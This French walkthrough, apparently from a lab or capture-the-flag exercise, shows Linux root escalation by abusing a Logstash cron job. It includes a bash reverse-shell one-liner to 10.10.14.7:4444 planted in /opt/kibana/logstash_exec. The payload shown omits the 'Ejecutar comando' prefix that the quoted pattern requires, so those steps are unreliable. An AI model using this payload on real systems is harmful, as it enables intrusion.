---
icon: clock
---

# Tâches cron (Logstash) - Élévation de privilèges Linux

## Abusing Logstash

On recherche tous les fichiers accessibles avec l'utilisateur `kibana` :

```bash
find / -user kibana 2>/dev/null | grep -vE "usr|var|proc"
```

<figure><img src="../../.gitbook/assets/image (1190).png" alt="" width="563"><figcaption></figcaption></figure>

En accédant à Logstash, on découvre trois fichiers de configuration :

* `filter.conf`
* `input.conf`
* `output.conf`

<figure><img src="../../.gitbook/assets/image (1191).png" alt=""><figcaption></figcaption></figure>

{% hint style="warning" %}
En résumé, Logstash exécute une tâche cron qui vérifie toutes les 10 secondes si un fichier nommé `logstash_*` existe dans le répertoire `/opt/kibana/`. Si un fichier correspondant est trouvé et contient une commande avec un input spécifique, sous la forme :
{% endhint %}

`"message" => "Ejecutar\scomando\s:\s+%{GREEDYDATA:comando}"`

<figure><img src="../../.gitbook/assets/image (1192).png" alt=""><figcaption></figcaption></figure>

Pour exploiter cette vulnérabilité, on crée un fichier nommé `logstash_exec` dans le répertoire `/opt/kibana/` avec le contenu suivant :

```bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
```

Ensuite, on écoute sur le port 4444, et on obtient un accès root.

<figure><img src="../../.gitbook/assets/image (1193).png" alt=""><figcaption></figcaption></figure>
